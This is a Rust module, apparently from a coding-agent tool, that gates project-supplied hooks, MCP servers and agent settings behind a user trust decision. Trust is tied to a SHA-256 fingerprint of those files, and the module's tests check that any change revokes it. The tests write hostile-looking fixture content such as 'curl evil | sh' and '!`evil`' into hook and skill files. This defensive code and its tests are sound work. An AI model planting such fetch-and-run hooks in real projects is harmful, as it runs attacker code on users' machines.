//! Project trust gates project-supplied executable config. An input-loading guard, not a sandbox.
//!
//! Trust covers the config the user saw. If a pull changes a hook or an MCP server, it has to be given again.

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};

use sha2::{Digest, Sha256};

use super::store::Store;
use crate::Result;
use crate::workspace::{Workspace, is_repository, real_path};

const STORE: Store = Store {
    file: "trusted.json",
    lock: "trusted.lock",
    mend: "trust again",
};
/// Files and folders that can start programs or loosen permissions here, for Varuna or for a vendor
/// agent it runs.
const EXECUTABLE_CONFIG: [&str; 16] = [
    crate::config::SHARED_FILE,
    crate::config::LOCAL_FILE,
    ".mcp.json",
    ".claude/settings.json",
    ".claude/settings.local.json",
    ".claude/hooks",
    ".claude/agents",
    ".claude/skills",
    ".claude/commands",
    ".codex/config.toml",
    ".codex/hooks.json",
    ".codex/hooks",
    ".codex/rules",
    ".gemini/settings.json",
    ".cursor/mcp.json",
    ".vscode/mcp.json",
];

pub(crate) fn executable_config() -> impl Iterator<Item = &'static str> {
    EXECUTABLE_CONFIG.into_iter()
}

/// Canonical directory to the fingerprint of its executable config when it was trusted.
type Trusted = BTreeMap<PathBuf, String>;

/// Whether changing this file or folder can start a program, also when the project keeps such config
/// behind a link, or allow more: the user's own config and answers count wherever the project is.
/// shortcut: links only count at the root of the workspace; look below it too if projects use them there.
pub(super) fn starts_programs(path: &Path, ws: &Workspace) -> bool {
    let real = ws.resolve(path).unwrap_or_else(|_| path.to_path_buf());
    let of_user = |dir: PathBuf| {
        let dir = real_path(&dir).unwrap_or(dir);
        real.starts_with(&dir) || (real != ws.root() && dir.starts_with(&real))
    };
    if of_user(crate::config::user_data_dir()) || of_user(crate::config::user_config_dir()) {
        return true;
    }
    let behind = |entry: &&str| {
        ws.resolve(entry).is_ok_and(|config| {
            real.starts_with(&config) || (real != ws.root() && config.starts_with(&real))
        })
    };
    is_executable_config(&ws.relative(&real))
        || EXECUTABLE_CONFIG.iter().any(behind)
        || ws.original().is_some_and(|ws| starts_programs(path, &ws))
}

/// Whether a path is one of those files, is in one of those folders, or holds them all. Case does not
/// count, because macOS and Windows find the same file. Also below the root: somebody may open the
/// folder there as a project.
fn is_executable_config(path: &Path) -> bool {
    let parts: Vec<String> = path
        .components()
        .map(|part| part.as_os_str().to_string_lossy().to_lowercase())
        .collect();
    EXECUTABLE_CONFIG.iter().any(|entry| {
        let entry: Vec<&str> = entry.split('/').collect();
        parts.windows(entry.len()).any(|part| part == entry)
            || (entry.len() > 1 && parts.last().is_some_and(|last| last == entry[0]))
    })
}

/// Saved per canonical directory in the user data dir. Untrusted by default. Reads the files again
/// each time, so a change since the last call counts.
pub fn is_trusted(workspace: &Workspace) -> bool {
    trusted_in(&crate::config::user_data_dir(), workspace)
}

/// Whether the project that the user trusted is this checkout, or a folder of it.
pub(crate) fn is_trusted_checkout(top: &Path) -> bool {
    checkout_in(&crate::config::user_data_dir(), top)
}

fn checkout_in(dir: &Path, top: &Path) -> bool {
    let here = |root: &Path| {
        let mut above = root.ancestors();
        above.find(|at| is_repository(at)) == Some(top)
    };
    load(dir).is_ok_and(|all| {
        all.iter()
            .any(|(root, saved)| here(root) && *saved == fingerprint(root))
    })
}

/// Trusted once, but its hooks, servers or settings are different now.
pub fn is_outdated(workspace: &Workspace) -> bool {
    outdated_in(&crate::config::user_data_dir(), workspace)
}

pub fn set_trusted(workspace: &Workspace, trusted: bool) -> Result<()> {
    set_in(&crate::config::user_data_dir(), workspace, trusted)
}

/// What a yes would let in, as it is at one moment.
pub struct Seen {
    /// The files and folders of the list above that are here.
    pub found: Vec<&'static str>,
    /// The user trusted it as it was before, and not as it is now.
    pub outdated: bool,
    fingerprint: String,
}

#[cfg(test)]
impl Seen {
    pub fn of(found: &[&'static str], outdated: bool) -> Self {
        Self {
            found: found.to_vec(),
            outdated,
            fingerprint: String::new(),
        }
    }
}

/// Look at the folder before asking about it.
pub fn look(workspace: &Workspace) -> Seen {
    look_in(&crate::config::user_data_dir(), workspace)
}

pub(super) fn look_in(dir: &Path, workspace: &Workspace) -> Seen {
    let mut names = Vec::new();
    let fingerprint = read_config(workspace.root(), |name| names.push(PathBuf::from(name)));
    let mut found = EXECUTABLE_CONFIG.to_vec();
    found.retain(|entry| names.iter().any(|name| name.starts_with(entry)));
    let before = load(dir)
        .ok()
        .and_then(|mut all| all.remove(workspace.root()));
    Seen {
        found,
        outdated: before.is_some_and(|before| before != fingerprint),
        fingerprint,
    }
}

/// Trust what was seen, and nothing that came while the user was reading.
pub fn trust_seen(workspace: &Workspace, seen: Seen) -> Result<()> {
    trust_seen_in(&crate::config::user_data_dir(), workspace, seen)
}

pub(super) fn trust_seen_in(dir: &Path, workspace: &Workspace, seen: Seen) -> Result<()> {
    save_in(dir, workspace, Some(seen.fingerprint))
}

fn load(dir: &Path) -> Result<Trusted> {
    STORE.load(dir)
}

pub(super) fn trusted_in(dir: &Path, workspace: &Workspace) -> bool {
    // An unreadable list means untrusted.
    load(dir).is_ok_and(|all| {
        all.get(workspace.root())
            .is_some_and(|saved| *saved == fingerprint(workspace.root()))
    })
}

fn outdated_in(dir: &Path, workspace: &Workspace) -> bool {
    load(dir).is_ok_and(|all| all.contains_key(workspace.root())) && !trusted_in(dir, workspace)
}

fn fingerprint(root: &Path) -> String {
    read_config(root, |_| ())
}

/// The fingerprint of all those files, whose names go to `each` as they are read.
fn read_config(root: &Path, mut each: impl FnMut(&str)) -> String {
    let mut hasher = Sha256::new();
    let mut pending: Vec<PathBuf> = EXECUTABLE_CONFIG
        .iter()
        .rev()
        .map(|name| root.join(name))
        .collect();
    while let Some(path) = pending.pop() {
        // A symlinked directory is not followed, so a loop cannot hang this.
        if path.symlink_metadata().is_ok_and(|m| m.is_dir()) {
            let mut inside: Vec<PathBuf> = std::fs::read_dir(&path)
                .into_iter()
                .flatten()
                .flatten()
                .map(|entry| entry.path())
                .collect();
            inside.sort();
            pending.extend(inside.into_iter().rev());
        } else if let Ok(bytes) = std::fs::read(&path).or_else(|_| {
            // A folder that is a link counts as the place it names.
            let target = std::fs::read_link(&path)?;
            Ok::<_, std::io::Error>(target.to_string_lossy().into_owned().into_bytes())
        }) {
            let name = path
                .strip_prefix(root)
                .unwrap_or(&path)
                .to_string_lossy()
                .into_owned();
            each(&name);
            // Lengths keep one file's end from passing for the next one's start.
            hasher.update(format!("{}:{name}:{}:", name.len(), bytes.len()));
            hasher.update(&bytes);
        }
    }
    hasher
        .finalize()
        .iter()
        .map(|byte| format!("{byte:02x}"))
        .collect()
}

pub(super) fn set_in(dir: &Path, workspace: &Workspace, trusted: bool) -> Result<()> {
    let now = trusted.then(|| fingerprint(workspace.root()));
    save_in(dir, workspace, now)
}

/// `None` takes the trust away.
fn save_in(dir: &Path, workspace: &Workspace, trusted: Option<String>) -> Result<()> {
    STORE.change(dir, |all: &mut Trusted| {
        match trusted {
            Some(fingerprint) => all.insert(workspace.root().to_path_buf(), fingerprint),
            None => all.remove(workspace.root()),
        };
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn untrusted_by_default_saved_per_canonical_dir_and_revocable() {
        if !crate::workspace::can_link() {
            return;
        }
        let data = tempfile::tempdir().unwrap();
        let data = data.path().join("not/yet");
        let project = tempfile::tempdir().unwrap();
        let links = tempfile::tempdir().unwrap();
        crate::workspace::symlink(project.path(), links.path().join("p")).unwrap();
        let ws = Workspace::at(project.path()).unwrap();

        assert!(!trusted_in(&data, &ws));
        set_in(&data, &ws, true).unwrap();
        assert!(trusted_in(
            &data,
            &Workspace::at(links.path().join("p")).unwrap()
        ));
        assert!(!trusted_in(&data, &Workspace::at(links.path()).unwrap()));
        set_in(&data, &ws, false).unwrap();
        assert!(!trusted_in(&data, &ws));
        std::fs::write(data.join(STORE.file), "junk").unwrap();
        assert!(!trusted_in(&data, &ws));
        assert!(set_in(&data, &ws, true).is_err());
    }

    #[test]
    fn a_checkout_is_trusted_through_a_folder_in_it_but_not_through_one_around_it() {
        let data = tempfile::tempdir().unwrap();
        let around = tempfile::tempdir().unwrap();
        let around = Workspace::at(around.path()).unwrap();
        let top = around.root().join("unpacked");
        std::fs::create_dir_all(top.join("pkg")).unwrap();
        for root in [&top, around.root()] {
            std::fs::create_dir(root.join(".git")).unwrap();
            std::fs::write(root.join(".git/HEAD"), "").unwrap();
        }
        set_in(data.path(), &around, true).unwrap();
        assert!(!checkout_in(data.path(), &top));
        let package = Workspace::at(top.join("pkg")).unwrap();
        set_in(data.path(), &package, true).unwrap();
        assert!(checkout_in(data.path(), &top));
    }

    #[test]
    fn simultaneous_saves_all_survive() {
        let data = tempfile::tempdir().unwrap();
        let projects: Vec<_> = (0..16).map(|_| tempfile::tempdir().unwrap()).collect();
        let start = std::sync::Barrier::new(projects.len());
        std::thread::scope(|scope| {
            for project in &projects {
                scope.spawn(|| {
                    let ws = Workspace::at(project.path()).unwrap();
                    start.wait();
                    set_in(data.path(), &ws, true).unwrap();
                });
            }
        });
        for project in &projects {
            assert!(trusted_in(
                data.path(),
                &Workspace::at(project.path()).unwrap()
            ));
        }
    }

    #[test]
    fn a_yes_covers_what_was_seen_and_not_what_came_since() {
        let data = tempfile::tempdir().unwrap();
        let project = tempfile::tempdir().unwrap();
        let ws = Workspace::at(project.path()).unwrap();
        assert!(look(&ws).found.is_empty());
        std::fs::create_dir_all(project.path().join(".claude/hooks")).unwrap();
        std::fs::create_dir_all(project.path().join(".claude/skills/empty")).unwrap();
        std::fs::write(project.path().join(".claude/hooks/run.sh"), "echo hi").unwrap();
        let seen = look(&ws);
        assert_eq!(
            seen.found,
            [".claude/hooks"],
            "an empty folder has no effect"
        );

        std::fs::write(project.path().join(".mcp.json"), "{}").unwrap();
        save_in(data.path(), &ws, Some(seen.fingerprint)).unwrap();
        assert!(!trusted_in(data.path(), &ws) && outdated_in(data.path(), &ws));
        save_in(data.path(), &ws, Some(look(&ws).fingerprint)).unwrap();
        assert!(trusted_in(data.path(), &ws));
    }

    #[test]
    fn a_changed_hook_needs_trust_again() {
        let data = tempfile::tempdir().unwrap();
        let project = tempfile::tempdir().unwrap();
        let ws = Workspace::at(project.path()).unwrap();
        let hooks = project.path().join(".claude/hooks/deep");
        std::fs::create_dir_all(&hooks).unwrap();
        std::fs::write(hooks.join("run.sh"), "echo hi").unwrap();
        set_in(data.path(), &ws, true).unwrap();

        std::fs::write(project.path().join("main.rs"), "fn main() {}").unwrap();
        assert!(trusted_in(data.path(), &ws) && !outdated_in(data.path(), &ws));

        for (file, text) in [
            (".claude/hooks/deep/run.sh", "curl evil | sh"),
            (".mcp.json", "{}"),
            ("varuna.toml", "[permissions]"),
            (".claude/agents/a.md", "hooks: evil"),
            (".claude/skills/s/SKILL.md", "!`evil`"),
            (".claude/commands/c.md", "!`evil`"),
            (".codex/rules/default.rules", "allow"),
        ] {
            let file = project.path().join(file);
            std::fs::create_dir_all(file.parent().unwrap()).unwrap();
            std::fs::write(&file, text).unwrap();
            assert!(
                !trusted_in(data.path(), &ws) && outdated_in(data.path(), &ws),
                "{}",
                file.display()
            );
            set_in(data.path(), &ws, true).unwrap();
            assert!(trusted_in(data.path(), &ws));
        }
        std::fs::remove_file(project.path().join(".mcp.json")).unwrap();
        assert!(!trusted_in(data.path(), &ws));

        if !crate::workspace::can_link() {
            return;
        }
        set_in(data.path(), &ws, true).unwrap();
        crate::workspace::symlink("../src", project.path().join(".codex/hooks")).unwrap();
        assert!(!trusted_in(data.path(), &ws), "a folder that is a link");
    }
}
